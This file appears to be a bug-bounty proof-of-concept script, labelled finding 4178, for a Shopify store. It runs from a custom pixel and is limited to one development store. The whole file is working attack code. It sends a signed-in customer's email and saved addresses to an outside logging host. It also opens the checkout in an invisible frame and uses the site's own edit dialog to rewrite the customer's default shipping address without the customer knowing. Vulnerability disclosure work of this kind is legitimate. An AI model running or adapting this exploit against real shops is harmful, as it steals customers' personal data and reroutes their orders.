// Security test, finding 4178, signed-in customer. Runs only on our own development store.
// Loaded by a custom pixel that staff with only the pixel right saved. It leaves the pixel sandbox through Shopify's video player.
(async () => {
  // the attacker collects the results on a web server; no attacker page and no special link are involved
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran) return; self.zqran = 1;
  let n = 0; const say = x => fetch('https://1iokrairs9ktkko8h90idjwj4q3sb41tk.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {}), S = t => new Promise(r => setTimeout(r, t));
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. a checkout needs something in the cart
  let c = await (await fetch('/cart.js')).json(), filled = 0;
  if (!c.item_count) {
    const p = (await (await fetch('/products.json?limit=50')).json()).products.find(p => p.variants[0].available && p.variants[0].requires_shipping);
    await fetch('/cart/add.js', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ id: p.variants[0].id, quantity: 1 }] }) });
    filled = 1; say('cart was empty, script added: ' + p.title);
  }
  // 2. the real checkout in an INVISIBLE frame of the same origin: the customer keeps looking at the shop
  const f = document.createElement('iframe');
  f.src = '/checkout'; f.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1';
  document.body.append(f);
  const D = () => f.contentDocument;
  const until = async fn => { for (let n = 0; n < 40; n++) { try { const r = fn(); if (r) return r; } catch (e) {} await S(500); } };
  const profile = () => { const m = D().querySelector('meta[name=serialized-graphql]').content; const a = m.match(/"shippingAddresses":(\[.*?\]),"storeCreditAccounts"/); return { email: (m.match(/"email":"([^"]+)"/) || [])[1], saved: JSON.parse(a[1]).map(x => x.id.split('/').pop() + (x.default ? ' (default)' : '') + ': ' + x.address.label) }; };
  const show = p => 'email=' + p.email + ' | saved address ' + p.saved.join(' | ');
  const p1 = await until(() => { const p = profile(); return p.saved.length && p; });
  if (!p1) return say('no signed-in customer with a saved address');
  say('CUSTOMER: ' + show(p1));
  // 3. change the saved default address with the page's own "Edit address" dialog
  await until(() => D().querySelector('button[aria-label="More actions for this address"]') || D().querySelector('button[aria-controls=deliveryAddress-content]')); await S(3000);
  const btn = t => [...D().querySelectorAll('button,[role=menuitem]')].find(b => t.test((b.ariaLabel || b.innerText || '').trim()));
  const tog = D().querySelector('button[aria-controls=deliveryAddress-content]'); if (tog && tog.getAttribute('aria-expanded') !== 'true') tog.click();
  await S(1500); (await until(() => btn(/^More actions for this address/))).click();
  await S(1200); (await until(() => btn(/^Edit/))).click();
  const e = await until(() => D().querySelector('[role=dialog] input[name=address1]')); await S(1000);
  e.focus(); e.select(); D().execCommand('insertText', 0, 'Jalan Penyerang 99'); e.blur(); await S(1000);
  btn(/^Save address/).click(); await S(6000);
  f.contentWindow.location.reload(); await S(4000);
  const p2 = await until(() => { const p = profile(); return p.saved.length && p; });
  say('AFTER CHANGE, loaded again from the server: ' + show(p2));
  if (filled) { await fetch('/cart/clear.js', { method: 'POST' }); say('cart emptied again'); }
  f.remove(); say('done');
})();